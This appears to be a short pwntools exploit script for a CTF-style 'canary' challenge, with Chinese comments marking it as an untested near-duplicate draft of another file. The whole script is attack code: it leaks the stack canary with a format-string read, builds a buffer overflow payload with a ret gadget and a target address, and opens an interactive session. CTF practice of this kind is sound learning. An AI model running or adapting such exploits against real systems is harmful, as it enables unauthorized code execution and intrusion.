# 注意：本文件与同目录 exp_副本.py 近重复（原稿均为 14 行，内容几乎相同），非定稿；定稿见 exp_副本.py。
# 定稿理由：副本解析 canary 时取 0x 后 16 位十六进制字符，对行尾杂字符更稳妥；且副本实际使用了已定义的 p2（saved-rbp 槽），而本文件定义了 p2 却未使用、改用 p64(0)。两者均未动态验证。
from pwn import*
p= process('./canary')
# p=remote("127.0.0.1", 30818)
p.sendline(b'%13$p')
p.recvuntil(b'chirps:\n')
canary = int(p.recvline().strip(), 16)   # 直接 int 转换，自动识别 0x 前缀
log.success(f'canary: {hex(canary)}')
p1=b'a'*56
p2=b'b'*8
bin=0x0004011FE
ret=0x00040101A
pad=p1+p64(canary)+p64(0)+p64(ret)+p64(bin)
p.send(pad)
p.interactive()